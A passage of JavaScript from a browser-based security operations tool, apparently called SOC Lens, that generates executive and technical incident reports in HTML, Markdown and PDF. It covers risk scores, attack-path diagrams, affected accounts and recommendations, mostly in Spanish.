    ${diagramaLateral(top) ? `<div class="diagram-wrap" data-style="margin-top:8px">${diagramaLateral(top)}</div>` : ''}
    <p class="small muted">${esc(plainNarrative(top))}</p>
    <div class="row noprint" data-style="justify-content:flex-start"><button class="ghost sm" type="button" data-map-inc="${top ? top.id : ''}">${tr('🗺️ Ver mapa de ataque interactivo')}</button></div>
  </div>

  <div class="rep-section"><h3>${tr('4. Qué está afectado y qué prioridad tiene')}</h3>
    <div class="mini-kpis">
      <div class="mini-kpi"><span>${tr('Eventos analizados')}</span><b>${fmtN(EVT.length)}</b></div>
      <div class="mini-kpi"><span>${tr('Cuentas afectadas')}</span><b>${fmtN(uniq(FINDINGS.flatMap((f) => f.users)).length)}</b></div>
      <div class="mini-kpi"><span>${tr('Equipos destino')}</span><b>${fmtN(uniq(FINDINGS.flatMap((f) => f.hosts)).length)}</b></div>
      <div class="mini-kpi"><span>${tr('Casos abiertos')}</span><b>${INCIDENTS.filter((i) => estadoInc(i) === 'Abierto').length}</b></div>
    </div>
    <div data-style="margin-top:10px">${topIncidentsTable()}</div>
  </div>

  <div class="rep-section"><h3>${tr('5. Qué recomendamos hacer')}</h3>${recommendationGrid()}</div>

  <div class="rep-section"><h3>${tr('6. Estado del caso')}</h3>${statusHtml()}
    <p class="small muted" data-style="margin-top:8px">${isUiEn() ? `The report is based on ${fmtN(EVT.length)} events from the file provided. Containment decisions must be validated with the system owner and the affected user.` : `El informe se basa en ${fmtN(EVT.length)} eventos del archivo entregado. Las decisiones de contención deben validarse con el propietario de los sistemas y el usuario afectado.`}</p>
  </div>

  ${techAnnexHtml(false)}
  <p class="rep-note noprint">${isUiEn() ? 'This is the executive report. Switch the view to <b>Full technical</b> if you need the evidence, MITRE and the detail of each finding. The PDF includes the technical annex.' : 'Este es el informe ejecutivo. Cambia la vista a <b>Técnico completo</b> si necesitas la evidencia, MITRE y el detalle de cada hallazgo. El PDF incluye el anexo técnico.'}</p>`;
}
function techReportHtml() {
  const r = generalRisk(), top = INCIDENTS[0];
  return `<div class="rep-cover">
    <div class="rep-kicker">${tr('Informe técnico · uso interno · confidencial')}</div>
    <h2>${tr('Informe de incidente:')} ${esc(top ? top.title : (isUiEn() ? 'no incidents' : 'sin incidentes'))}</h2>
    <p class="rep-lead">${esc(iaResumen || summaryNow())}</p>
    ${factsHtml()}
  </div>
  <div class="rep-section"><h3>${tr('1. Resumen y decisión')}</h3><div class="exec-grid">${execBullets().map(([t, d]) => `<div class="exec-card"><b>${esc(t)}</b><p>${esc(d)}</p></div>`).join('')}</div></div>
  <div class="rep-section"><h3>${tr('2. Nivel de riesgo')}</h3>${riskMeterHtml(r.score, r.general)}<p class="small" data-style="margin-top:8px">${esc(riskText(r.general))}</p>${diagramaSeveridadHtml()}</div>
  <div class="rep-section"><h3>${tr('3. Secuencia del ataque')}</h3><p class="small">${tr('Ruta crítica: solo señales críticas y altas, más la lateralidad esencial.')}</p><div class="diagram-wrap">${diagramaAtaque(top)}</div>${diagramaLateral(top) ? `<div class="diagram-wrap" data-style="margin-top:8px">${diagramaLateral(top)}</div>` : ''}<p class="small muted">${esc(plainNarrative(top))}</p></div>
  <div class="rep-section"><h3>${tr('4. Flujo de respuesta')}</h3><div data-style="display:flex;flex-wrap:wrap;gap:8px;align-items:stretch">${fasesHtml()}</div></div>
  ${techAnnexHtml(true)}`;
}
function renderReport() {
  if (!analyzed) return;
  const mode = reportMode === 'tecnico' ? 'tecnico' : 'ejecutivo';
  $('report').innerHTML = mode === 'tecnico' ? techReportHtml() : execReportHtml();
  if ($('repMode')) $('repMode').value = mode;
  if ($('repAi')) $('repAi').textContent = iaResumen ? '🤖 Regenerar resumen IA' : '🤖 Resumen IA';
  if ($('pdf')) $('pdf').textContent = mode === 'ejecutivo' ? '📄 PDF ejecutivo' : '📄 PDF técnico';
  dirty.delete('rep');
}
function reportMarkdown() { return withLang(idiomaActual(), reportMarkdownCore); }
function reportMarkdownCore() {
  const top = INCIDENTS[0], r = generalRisk();
  const L = [];
  L.push(`# ${reportMode === 'tecnico' ? BI('Informe técnico de seguridad', 'Security technical report') : BI('Informe ejecutivo de seguridad', 'Security executive report')}`);
  L.push('');
  L.push(`**${BI('Organización', 'Organization')}:** ${tr(entidadNombre())}  `);
  L.push(`**${BI('Generado', 'Generated')}:** ${fmt(new Date())}  `);
  L.push(`**${BI('Riesgo', 'Risk')}:** ${tr(r.general)} (${r.score}/100)  `);
  L.push(`**${BI('Casos / señales', 'Cases / signals')}:** ${INCIDENTS.length} / ${FINDINGS.length}  `);
  L.push(`**${BI('Huella del archivo', 'File fingerprint')}:** ${FILE_HASH || BI('no disponible', 'not available')}`);
  L.push('');
  L.push(`## ${BI('Resumen para decisión', 'Summary for decision')}`);
  L.push(iaResumen || summaryNow());
  L.push('');
  execBullets().forEach(([t, d]) => L.push(`### ${t}\n${d}\n`));
  L.push(`## ${BI('Cómo ocurrió', 'How it happened')}`);
  const stages = REP_STAGES.map((s) => {
    const fs = top ? top.findings.filter((f) => s.tactics.includes(f.tactic)) : [];
    return `${tr(s.label)}: ${fs.length ? BI(`${fs.length} señal(es)`, `${fs.length} signal(s)`) : BI('sin evidencia', 'no evidence')}`;
  });
  stages.forEach((s, i) => L.push(`${i + 1}. ${s}`));
  L.push('');
  if (top) L.push(plainNarrative(top));
  L.push('');
  L.push(`## ${BI('Incidentes', 'Incidents')}`);
  INCIDENTS.forEach((i) => {
    L.push(`### ${i.id} · ${BI(i.title, plainIncidentTitleEn(i))} [${tr(i.sev)}]`);
    fichaInterna(i).forEach(([k, v]) => L.push(`- **${tr(k)}:** ${v}`));
    L.push('');
  });
  const a = prioritizedActions();
  L.push(`## ${BI('Recomendaciones', 'Recommendations')}`);
  L.push(`**${BI('Ahora', 'Now')}:**`); a.now.forEach((x) => L.push(`- ${x}`));
  L.push(`**24–72 h:**`); a.next.forEach((x) => L.push(`- ${x}`));
  L.push(`**${BI('Prevención', 'Prevention')}:**`); a.prevent.forEach((x) => L.push(`- ${x}`));
  L.push('');
  L.push(`## ${BI('Anexo técnico', 'Technical annex')}`);
  L.push(`- ${BI('Eventos analizados', 'Events analyzed')}: ${EVT.length}`);
  L.push(`- ${BI('Hojas', 'Sheets')}: ${SHEETS.map((s) => `${s.name} (${s.rows})`).join(', ') || '—'}`);
  L.push(`- ${BI('Rango', 'Range')}: ${TIMED.length ? `${fmt(TIMED[0].ts)} → ${fmt(TIMED[TIMED.length - 1].ts)}` : BI('sin fechas', 'no dates')}`);
  FINDINGS.slice(0, 40).forEach((f) => L.push(`- ${f.id} [${tr(f.sev)}] ${fx(f).title} · ${f.mitre.join(', ') || '—'} · ${f.evidenceTotal} ev.`));
  L.push('');
  L.push(`## ${BI('Limitaciones', 'Limitations')}`);
  L.push(`- ${BI('Análisis local basado en reglas; no sustituye la validación de un analista.', 'Local rule-based analysis; it does not replace an analyst\'s validation.')}`);
  L.push(`- ${BI('Las fechas usan la hora local del navegador.', 'Dates use the browser\'s local time.')}`);
  L.push(`- ${BI('No se consultan fuentes externas de reputación automáticamente.', 'External reputation sources are not queried automatically.')}`);
  return L.join('\n');
}

/* ---------- PDF ---------- */
async function attackDiagramPng(inc) {
  try {
    if (!inc) return null;
    const wrap = document.createElement('div');
    wrap.style.cssText = 'position:fixed;left:-99999px;top:0;width:1120px;background:#fff';
    wrap.innerHTML = diagramaAtaque(inc);
    document.body.appendChild(wrap);
    const svg = wrap.querySelector('svg');
    const png = svg ? await svgToPng(svg, 2) : null;
    wrap.remove();
    return png ? await rasterToJpeg(png, 1600, 0.9) : null;
  } catch (e) { console.warn(e); return null; }
}
async function lateralDiagramPng(inc) {
  try {
    if (!inc || !lateralFinding(inc)) return null;
    const wrap = document.createElement('div');
    wrap.style.cssText = 'position:fixed;left:-99999px;top:0;width:1120px;background:#fff';
    wrap.innerHTML = diagramaLateral(inc);
    document.body.appendChild(wrap);
    const svg = wrap.querySelector('svg');
    const png = svg ? await svgToPng(svg, 2) : null;
    wrap.remove();
    return png ? await rasterToJpeg(png, 1600, 0.9) : null;
  } catch (e) { console.warn(e); return null; }
}
async function buildExecutivePdf(doc, top, r) {
  const PW = 210, PH = 297, M = 14;
  const C = {
    navy: [10, 17, 33], panel: [17, 28, 49], panel2: [23, 37, 63],
    white: [248, 250, 252], ink: [15, 23, 42], mut: [100, 116, 139],
    mut2: [148, 163, 184], line: [226, 232, 240], bg: [246, 248, 251],
    cyan: [34, 211, 238], violet: [139, 92, 246], rose: [244, 63, 94],
    amber: [245, 158, 11], green: [34, 197, 94], orange: [249, 115, 22]
  };
  const clean = (s) => tr(pdfEnText(String(s ?? '')))
    .replace(/→/g, '->').replace(/←/g, '<-').replace(/[—–]/g, '-')
    .replace(/[“”]/g, '"').replace(/[‘’]/g, "'").replace(/…/g, '...')
    .replace(/[«»]/g, '"');
  const fill = (c) => doc.setFillColor(c[0], c[1], c[2]);
  const stroke = (c, w = 0.2) => { doc.setDrawColor(c[0], c[1], c[2]); doc.setLineWidth(w); };
  const rect = (x, y, w, h, c, rad = 0) => {
    fill(c);
    if (rad) doc.roundedRect(x, y, w, h, rad, rad, 'F'); else doc.rect(x, y, w, h, 'F');
  };
  const frame = (x, y, w, h, c, rad = 0, lw = 0.25) => {
    stroke(c, lw);
    if (rad) doc.roundedRect(x, y, w, h, rad, rad, 'S'); else doc.rect(x, y, w, h, 'S');
  };
  const text = (s, x, y, o = {}) => {
    doc.setFont(o.font || 'helvetica', o.bold ? 'bold' : 'normal');
    doc.setFontSize(o.size || 9);
    const c = o.color || C.ink; doc.setTextColor(c[0], c[1], c[2]);
    if (o.spacing) doc.setCharSpace(o.spacing);
    doc.text(clean(s), x, y, { align: o.align || 'left', maxWidth: o.maxWidth || 0 });
    if (o.spacing) doc.setCharSpace(0);
  };
  const wrapped = (s, x, y, maxW, size, color, bold = false, lh = 1.4) => {
    doc.setFont('helvetica', bold ? 'bold' : 'normal'); doc.setFontSize(size);
    doc.setTextColor(color[0], color[1], color[2]);
    const lines = doc.splitTextToSize(clean(s), maxW);
    lines.forEach((ln, i) => doc.text(ln, x, y + i * size * lh * 0.3528));
    return y + lines.length * size * lh * 0.3528;
  };
  const sevColor = (s) => C[({ 'Crítico': 'rose', 'Alto': 'amber', 'Medio': 'violet', 'Bajo': 'cyan' })[s] || 'mut2'];
  const header = (num, label) => {
    rect(0, 0, PW, 18, C.navy);
    rect(0, 0, PW, 2.2, C.cyan);
    rect(0, 0, 56, 2.2, C.violet);
    text('SOC LENS', M, 10.5, { size: 9, bold: true, color: C.white, spacing: 0.8 });
    text('INFORME EJECUTIVO DE SEGURIDAD', M, 14, { size: 5.8, color: C.mut2, spacing: 0.5 });
    text(`${num}  ·  ${label.toUpperCase()}`, PW - M, 10.6, { size: 6.6, bold: true, color: C.cyan, align: 'right', spacing: 0.5 });
    text('CONFIDENCIAL · USO INTERNO', PW - M, 14.2, { size: 5.4, color: C.mut2, align: 'right' });
  };
  const sectionNumber = (num, label, y = 32) => {
    text(num, M, y, { size: 8, bold: true, color: C.cyan, spacing: 1 });
    text(label, M + 9, y, { size: 17, bold: true, color: C.ink });
    rect(M, y + 3.5, 34, 1.2, C.cyan);
  };
  const footer = (p) => {
    if (p === 1) {
      stroke(C.panel2, 0.3); doc.line(M, 278, PW - M, 278);
      text('SOC Lens v5 · Informe generado localmente · Confidencial', M, 284, { size: 6.2, color: C.mut2 });
      text(`Página ${p}`, PW - M, 284, { size: 6.2, color: C.mut2, align: 'right' });
    } else {
      stroke(C.line, 0.3); doc.line(M, 282, PW - M, 282);
      text('SOC Lens v5 · USO INTERNO · CONFIDENCIAL', M, 287, { size: 6, color: C.mut, spacing: 0.3 });
      text(`Página ${p}`, PW - M, 287, { size: 6, color: C.mut, align: 'right' });
      text(srcName || 'demo', PW / 2, 287, { size: 6, color: C.mut2, align: 'center' });
    }
  };

  const counts = { 'Crítico': 0, 'Alto': 0, 'Medio': 0, 'Bajo': 0 };
  INCIDENTS.forEach((i) => { counts[i.sev] = (counts[i.sev] || 0) + 1; });
  const open = INCIDENTS.filter((i) => estadoInc(i) === 'Abierto').length;
  const users = uniq(FINDINGS.flatMap((f) => f.users)).length;
  const hosts = uniq(FINDINGS.flatMap((f) => f.hosts)).length;
  const sev = r.general || (top ? top.sev : 'Sin hallazgos');
  const accent = sevColor(sev);

  /* ---------- PORTADA ---------- */
  rect(0, 0, PW, PH, C.navy);
  for (let i = 0; i < 7; i++) {
    stroke([24, 42, 70], 0.35);
    doc.circle(168, 62, 14 + i * 9, 'S');
  }
  for (let i = 0; i < 8; i++) {
    const a = i * Math.PI / 4, x = 168 + Math.cos(a) * 38, y = 62 + Math.sin(a) * 38;
    stroke([30, 52, 86], 0.4); doc.line(168, 62, x, y);
    fill(i % 2 ? C.cyan : C.violet); doc.circle(x, y, 1.3, 'F');
  }
  rect(0, 0, PW, 5, C.cyan);
  rect(0, 0, 72, 5, C.violet);
  rect(M, 17, 19, 19, C.cyan, 4);
  text('SL', M + 9.5, 27.2, { size: 11, bold: true, color: C.navy, align: 'center' });
  text('SOC LENS', M + 24, 23, { size: 11, bold: true, color: C.white, spacing: 0.8 });
  text('SECURITY OPERATIONS CENTER', M + 24, 28, { size: 5.4, color: C.mut2, spacing: 0.7 });
  rect(150, 8, 46, 9, C.navy, 4);
  text('CONFIDENCIAL · USO INTERNO', PW - M, 14, { size: 6.2, bold: true, color: C.mut2, align: 'right', spacing: 0.5 });

  text('INFORME EJECUTIVO', M, 54, { size: 8, bold: true, color: C.cyan, spacing: 1.4 });
  text('INFORME', M, 71, { size: 31, bold: true, color: C.white });
  text('EJECUTIVO DE SEGURIDAD', M, 88, { size: 16, bold: true, color: C.cyan });
  rect(M, 92, 48, 1.5, C.cyan);
  const caseTitle = top ? shortTxt(plainIncidentTitle(top), 96) : 'Sin incidentes relevantes';
  const caseEnd = wrapped(caseTitle, M, 103, 168, 15, C.white, true, 1.15);
  text(top ? top.id : 'SOC-REPORT', M, caseEnd + 8, { size: 7, bold: true, color: C.cyan, spacing: 0.8 });
  text(`${fmt(new Date())}  ·  ${tr(entidadNombre())}`, M, caseEnd + 13.5, { size: 7.2, color: C.mut2 });

  const kpis = [
    ['INCIDENTES', fmtN(INCIDENTS.length), C.cyan],
    ['SEÑALES', fmtN(FINDINGS.length), C.violet],
    ['CUENTAS', fmtN(users), C.amber],
    ['EVENTOS', fmtN(EVT.length), C.white]
  ];
  kpis.forEach(([lab, val, col], i) => {
    const x = M + i * 46.5, y = 137;
    rect(x, y, 42.5, 29, C.panel, 3);
    rect(x, y, 42.5, 1.2, col);
    text(lab, x + 5, y + 7, { size: 5.4, bold: true, color: C.mut2, spacing: 0.5 });
    text(val, x + 5, y + 21, { size: 19, bold: true, color: C.white });
  });

  rect(M, 174, 182, 66, C.panel, 4);
  rect(M, 174, 3.5, 66, accent);
  text('RIESGO GENERAL', M + 10, 184, { size: 6, bold: true, color: C.mut2, spacing: 0.8 });
  text(String(r.score), M + 10, 211, { size: 38, bold: true, color: accent });
  text('/ 100', M + 39, 210, { size: 8, color: C.mut2 });
  fill(accent); doc.roundedRect(M + 10, 218, 148, 3.2, 1.6, 1.6, 'F');
  text((isUiEn() ? (I18N.en.sevs[sev] || sev) : sev).toUpperCase(), M + 10, 230, { size: 6.2, bold: true, color: accent, spacing: 1 });
  text(`${BI('Casos abiertos', 'Open cases')} ${open} · ${FINDINGS.length} ${BI('señales', 'signals')} · ${INCIDENTS.length} ${BI('casos', 'cases')}`, M + 10, 236, { size: 6.4, color: C.mut2 });
  wrapped(riskText(sev), M + 100, 182, 74, 7.2, C.mut2, false, 1.35);
  const reasons = top ? riskReasons(top).slice(0, 3) : [];
  if (reasons.length) {
    text('FACTORES DE RIESGO', M + 100, 195, { size: 5.2, bold: true, color: C.cyan, spacing: 0.6 });
    reasons.forEach((x, i) => {
      fill(C.cyan); doc.circle(M + 102, 201 + i * 4.6, 1, 'F');
      text(shortTxt(x, 72), M + 106, 202 + i * 4.6, { size: 6.2, color: C.mut2 });
    });
  }

  stroke(C.panel2, 0.3); doc.line(M, 260, PW - M, 260);
  text('Generado localmente por SOC Lens. Este informe resume señales correlacionadas y no sustituye la validación de un analista.', M, 268, { size: 6.6, color: C.mut2 });
  text(`${BI('Archivo', 'File')}: ${shortTxt(srcName || 'demo', 54)}`, M, 273, { size: 6.2, color: C.mut });
  text(`SHA-256: ${(FILE_HASH || BI('no disponible', 'not available')).slice(0, 42)}...`, M, 277.5, { size: 5.4, color: C.mut2 });
  footer(1);

  /* ---------- PÁGINA 2 ---------- */
  doc.addPage();
  rect(0, 0, PW, PH, C.bg);
  header('01', BI('Lectura ejecutiva', 'Executive reading'));
  sectionNumber('01', BI('Lo que necesita saber', 'What you need to know'), 34);
  const summary = shortTxt(iaResumen || summaryNow(), 640);
  rect(M, 44, 182, 43, C.navy, 3);
  rect(M, 44, 3, 43, C.cyan);
  wrapped(summary, M + 9, 54, 164, 8.4, C.white, false, 1.45);
  text(BI('RESUMEN PARA DECISIÓN', 'DECISION SUMMARY'), M + 9, 48.5, { size: 5.5, bold: true, color: C.cyan, spacing: 0.8 });

  const dB = decide(top);
  const whenTop = top && top.t0 ? `${fmt(top.t0)} -> ${fmt(top.t1)}` : BI('el periodo analizado', 'the analyzed period');
  const chainTop = top ? top.tactics.slice().sort((a, b) => (TAC_ORDER[a] ?? 99) - (TAC_ORDER[b] ?? 99)).slice(0, 6).map((t) => tacPlain(t)).join(' -> ') : BI('sin secuencia', 'no sequence');
  const bullets = top ? [
    [BI('Qué pasó', 'What happened'), `${plainIncidentTitle(top)}. ${top.findings.length} ${BI('señales y', 'signals and')} ${top.eventCount} ${BI('eventos entre', 'events between')} ${whenTop}. ${BI('Secuencia', 'Sequence')}: ${chainTop}.`],
    [BI('A quién afecta', 'Who is affected'), `${BI('Cuentas', 'Accounts')}: ${top.users.slice(0, 6).join(', ') || BI('no identificadas', 'not identified')}. ${BI('Equipos', 'Hosts')}: ${top.hosts.slice(0, 6).join(', ') || BI('no identificados', 'not identified')}.`],
    [BI('¿Hubo acceso?', 'Was there access?'), top.hasSuccess ? BI('Sí, hay evidencia de al menos un inicio de sesión exitoso. Revocar sesiones y restablecer credenciales.', 'Yes, there is evidence of at least one successful sign-in. Revoke sessions and reset credentials.') : BI('No se confirmó acceso exitoso en los registros; validar con el usuario y el propietario del equipo.', 'No successful access was confirmed in the records; validate with the user and the equipment owner.')],
    [BI('Qué hacer primero', 'What to do first'), `${dB.nivel}. ${dB.accion}`]
  ] : execBullets();
  bullets.forEach(([lab, val], i) => {
    const x = M + (i % 2) * 94, y = 95 + Math.floor(i / 2) * 39;
    rect(x, y, 88, 38, C.white, 3);
    frame(x, y, 88, 38, C.line, 3);
    rect(x, y, 3, 38, i === 0 ? C.cyan : i === 1 ? C.violet : i === 2 ? C.amber : C.rose);
    text(lab.toUpperCase(), x + 8, y + 7.5, { size: 5.8, bold: true, color: C.mut, spacing: 0.5 });
    wrapped(shortTxt(val, 360), x + 8, y + 13, 74, 6.4, C.ink, false, 1.2);
  });

  text('NIVEL DE RIESGO', M, 181, { size: 6, bold: true, color: C.mut, spacing: 0.8 });
  text(String(r.score), M, 195, { size: 26, bold: true, color: accent });
  text('/ 100', M + 27, 195, { size: 8, color: C.mut });
  text(sev, M + 45, 194, { size: 8, bold: true, color: accent });
  fill(C.line); doc.roundedRect(M + 72, 188, 110, 4, 2, 2, 'F');
  fill(accent); doc.roundedRect(M + 72, 188, 110 * Math.max(.03, Math.min(1, r.score / 100)), 4, 2, 2, 'F');
  wrapped(riskText(sev), M + 72, 198, 110, 7.8, C.ink, false, 1.35);

  text('DISTRIBUCIÓN DE CASOS', M, 218, { size: 6, bold: true, color: C.mut, spacing: 0.8 });
  const totalInc = Math.max(1, INCIDENTS.length);
  let bx = M;
  ['Crítico', 'Alto', 'Medio', 'Bajo'].forEach((s) => {
    const w = 182 * (counts[s] || 0) / totalInc;
    if (w > 0) { fill(sevColor(s)); doc.rect(bx, 223, Math.max(0.6, w), 5, 'F'); bx += w; }
  });
  ['Crítico', 'Alto', 'Medio', 'Bajo'].forEach((s, i) => {
    const x = M + i * 46;
    fill(sevColor(s)); doc.circle(x + 1.5, 234, 1.4, 'F');
    text(`${s}  ${counts[s] || 0}`, x + 5, 235.4, { size: 6.4, color: C.ink });
  });

  rect(M, 246, 182, 23, C.white, 3);
  frame(M, 246, 182, 23, C.line, 3);
  text('LECTURA DEL ANALISTA', M + 8, 253, { size: 5.6, bold: true, color: C.mut, spacing: 0.6 });
  wrapped(`${BI('El caso prioritario es', 'The priority case is')} ${top ? top.id + ' · ' + plainIncidentTitle(top) : BI('sin incidentes', 'no incidents')} ${BI('con riesgo', 'with risk')} ${r.score}/100. ${open} ${BI('caso(s) permanecen abiertos', 'case(s) remain open')}.`, M + 8, 258.5, 166, 7.2, C.ink, false, 1.3);
  footer(2);

  /* ---------- PÁGINA 3 ---------- */
  doc.addPage();
  rect(0, 0, PW, PH, C.bg);
  header('02', 'Cómo ocurrió');
  sectionNumber('02', BI('La ruta del ataque', 'The attack path'), 34);
  const flow = await attackDiagramPng(top);
  const lateral = await lateralDiagramPng(top);
  const mapImg = await mapImageForPdf(top);
  if (flow) {
    doc.addImage(flow, 'JPEG', M, 44, 182, 40.6, undefined, 'FAST');
    frame(M, 44, 182, 40.6, C.line, 2);
  } else {
    rect(M, 44, 182, 40, C.panel2, 2);
    text('Sin diagrama de ruta disponible', M + 8, 66, { size: 8, color: C.white });
  }
  text('Ruta crítica · solo señales críticas y altas', M, 89.5, { size: 6.4, color: C.mut });

  if (lateral) {
    doc.addImage(lateral, 'JPEG', M, 96, 182, 26, undefined, 'FAST');
    frame(M, 96, 182, 26, C.line, 2);
    text('Movimiento lateral esencial', M, 126, { size: 6.4, color: C.mut });
  }

  const mapY = lateral ? 134 : 102;
  const mapH = 76;
  if (mapImg) {
    doc.addImage(mapImg, 'JPEG', M, mapY, 101.3, mapH, undefined, 'FAST');
    frame(M, mapY, 101.3, mapH, C.panel2, 2, 0.4);
    text(`Mapa de ataque · ${top ? top.id : ''}`, M, mapY + mapH + 4, { size: 6.2, color: C.mut });
  }

  const rx = M + 108;
  rect(rx, mapY, 74, mapH, C.white, 3);
  frame(rx, mapY, 74, mapH, C.line, 3);
  rect(rx, mapY, 74, 3, C.amber);
  text('ACCIÓN INMEDIATA', rx + 7, mapY + 11, { size: 6.2, bold: true, color: C.amber, spacing: 0.6 });
  const acts = prioritizedActions().now.slice(0, 3);
  let ay = mapY + 18;
  acts.forEach((a, i) => {
    fill(C.amber); doc.circle(rx + 8, ay - 1.1, 1.5, 'F');
    ay = wrapped(a, rx + 12, ay, 56, 6.6, C.ink, false, 1.3) + 2.6;
  });
  text('QUÉ CAMBIÓ', rx + 7, mapY + 56, { size: 5.8, bold: true, color: C.mut, spacing: 0.5 });
  wrapped(shortTxt((top && top.tactics.slice().sort((a, b) => (TAC_ORDER[a] ?? 99) - (TAC_ORDER[b] ?? 99)).map((t) => tacPlain(t)).join(' -> ')) || 'Sin secuencia', 150), rx + 7, mapY + 61, 60, 6.6, C.ink, false, 1.3);

  text('NARRATIVA DEL INCIDENTE', M, 226, { size: 5.8, bold: true, color: C.mut, spacing: 0.6 });
  wrapped(shortTxt(plainNarrative(top), 420), M, 232, 182, 7.6, C.ink, false, 1.45);
  footer(3);

  /* ---------- PÁGINA 4 ---------- */
  doc.addPage();
  rect(0, 0, PW, PH, C.bg);
  header('03', 'Impacto y respuesta');
  sectionNumber('03', 'Qué está afectado', 34);
  const imp = [
    ['EVENTOS', fmtN(EVT.length), C.cyan],
    ['CUENTAS', fmtN(users), C.violet],
    ['EQUIPOS', fmtN(hosts), C.amber],
    ['ABIERTOS', fmtN(open), C.rose]
  ];
  imp.forEach(([lab, val, col], i) => {
    const x = M + i * 46.5;
    rect(x, 44, 42.5, 20, C.white, 2);
    frame(x, 44, 42.5, 20, C.line, 2);
    rect(x, 44, 42.5, 1.2, col);
    text(lab, x + 5, 50.2, { size: 5.2, bold: true, color: C.mut, spacing: 0.4 });
    text(val, x + 5, 59, { size: 14, bold: true, color: C.ink });
  });

  const tx = M, ty = 72, tw = 182;
  rect(tx, ty, tw, 7, C.navy);
  text('CASO', tx + 3, ty + 4.7, { size: 5.4, bold: true, color: C.white });
  text('GRAVEDAD', tx + 22, ty + 4.7, { size: 5.4, bold: true, color: C.white });
  text('QUÉ SE OBSERVÓ', tx + 46, ty + 4.7, { size: 5.4, bold: true, color: C.white });
  text('ACCIÓN', tx + 139, ty + 4.7, { size: 5.4, bold: true, color: C.white });
  INCIDENTS.slice(0, 4).forEach((i, idx) => {
    const y = ty + 7 + idx * 9;
    rect(tx, y, tw, 9, idx % 2 ? C.bg : C.white);
    text(i.id, tx + 3, y + 6, { size: 6.4, bold: true, color: C.ink });
    fill(sevColor(i.sev)); doc.circle(tx + 24, y + 4.5, 1.5, 'F');
    text(i.sev, tx + 27, y + 6, { size: 5.8, color: sevColor(i.sev) });
    text(shortTxt(plainIncidentTitle(i), 54), tx + 46, y + 6, { size: 5.8, color: C.ink });
    wrapped(decide(i).nivel, tx + 139, y + 4.6, 40, 5.0, C.mut, false, 1.0);
    stroke(C.line, 0.2); doc.line(tx, y + 9, tx + tw, y + 9);
  });

  const tableEnd = ty + 7 + Math.min(4, INCIDENTS.length) * 9;
  if (tableEnd < 114) {
    const cy = tableEnd + 4;
    rect(M, cy, 182, 10, C.white, 2);
    frame(M, cy, 182, 10, C.line, 2);
    rect(M, cy, 3, 10, accent);
    text('LECTURA DE PRIORIDAD', M + 8, cy + 4.2, { size: 5.2, bold: true, color: C.mut, spacing: 0.5 });
    text(`Máxima severidad ${sev} · ${open} caso(s) abierto(s) · ${FINDINGS.length} señales · ${INCIDENTS.length} casos`, M + 8, cy + 8, { size: 6.2, color: C.ink });
  }

  text('RECOMENDACIONES', M, 124, { size: 6, bold: true, color: C.mut, spacing: 0.8 });
  const a = prioritizedActions();
  [['AHORA · CONTENCIÓN', a.now, C.rose], ['24–72 H · INVESTIGACIÓN', a.next, C.amber], ['PREVENCIÓN', a.prevent, C.cyan]].forEach(([lab, arr, col], i) => {
    const x = M + i * 62.5, y = 130;
    rect(x, y, 57, 63, C.white, 3);
    frame(x, y, 57, 63, C.line, 3);
    rect(x, y, 57, 2.5, col);
    text(lab, x + 6, y + 9, { size: 5.3, bold: true, color: col, spacing: 0.3 });
    let yy = y + 16;
    arr.slice(0, 3).forEach((s) => {
      fill(col); doc.circle(x + 7, yy - 1, 1.1, 'F');
      yy = wrapped(s, x + 10, yy, 41, 6.1, C.ink, false, 1.3) + 2.2;
    });
  });

  text(BI('ESTADO DEL CASO', 'CASE STATUS'), M, 204, { size: 6, bold: true, color: C.mut, spacing: 0.8 });
  const st = triageState();
  const statuses = [...ESTADOS.map((s) => [s, st[s], C.cyan]), ['Pasos pendientes', pbPendientes(), C.amber]];
  statuses.forEach(([lab, val, col], i) => {
    const x = M + i * 30.5;
    rect(x, 209, 27.5, 22, C.white, 2);
    frame(x, 209, 27.5, 22, C.line, 2);
    rect(x, 209, 27.5, 1.2, col);
    text(shortTxt(lab, 15), x + 3, 215, { size: 4.7, color: C.mut });
    text(String(val), x + 3, 225, { size: 10, bold: true, color: C.ink });
  });

  text('INDICADORES Y LIMITACIONES', M, 242, { size: 6, bold: true, color: C.mut, spacing: 0.8 });
  const ioc = Object.entries(IOC).slice(0, 3).map(([k, v]) => `${k}: ${v.slice(0, 6).join(', ') || '—'}`).join('   ·   ');
  wrapped(shortTxt(ioc || 'Sin indicadores extraídos.', 240), M, 248, 182, 6.2, C.ink, false, 1.3);
  wrapped('Análisis local basado en reglas y en los registros disponibles. Las fechas usan la hora local del navegador. No consulta reputación externa automáticamente y no sustituye la validación de un analista.', M, 258, 182, 6.2, C.mut, false, 1.3);
  text(`SHA-256 ${shortTxt(FILE_HASH || 'no disponible', 64)}`, M, 270, { size: 5.2, color: C.mut2 });
  footer(4);
}


async function exportPdf() { return withLangAsync(idiomaActual(), exportPdfCore); }
async function exportPdfCore() {
  if (!analyzed) { toast('Primero analiza datos.', 'warn'); return; }
  if (!libStatus().pdf) { toast('jsPDF no está disponible. Revisa la conexión.', 'err'); return; }
  const mode = reportMode === 'tecnico' ? 'tecnico' : 'ejecutivo';
  const top = INCIDENTS[0], r = generalRisk();
  showLoading('Generando PDF', 'Preparando el informe y los diagramas…');
  await tick(40);
  try {
    const { jsPDF } = window.jspdf;
    const doc = new jsPDF({ unit: 'mm', format: 'a4' });
    doc.setProperties({ title: `Informe ${mode} SOC Lens`, subject: 'Incidente de seguridad', author: 'SOC Lens', creator: `SOC Lens v${VERSION}` });
    if (mode === 'ejecutivo') {
      await buildExecutivePdf(doc, top, r);
      doc.save(`informe_ejecutivo_${stamp()}.pdf`);
      toast('PDF ejecutivo generado', 'ok');
      return;
    }
    const P = pdfWriter(doc);
    P.line('CONFIDENCIAL · USO INTERNO', { size: 8, bold: true, color: 150, gap: 2 });
    P.line(mode === 'tecnico' ? 'Informe técnico de seguridad' : 'Informe ejecutivo de seguridad', { size: 19, bold: true, gap: 2 });
    P.line(top ? plainIncidentTitle(top) : 'Sin incidentes relevantes', { size: 13, bold: true, gap: 4 });
    P.line(`Organización: ${tr(entidadNombre())}`, { size: 9 });
    P.line(`${BI('Generado', 'Generated')}: ${fmt(new Date())} · ${BI('Archivo', 'File')}: ${srcName || 'demo'}`, { size: 9 });
    P.line(`${BI('Riesgo general', 'Overall risk')}: ${tr(r.general)} (${r.score}/100) · ${BI('Casos', 'Cases')}: ${INCIDENTS.length} · ${BI('Señales', 'Signals')}: ${FINDINGS.length}`, { size: 9, gap: 4 });

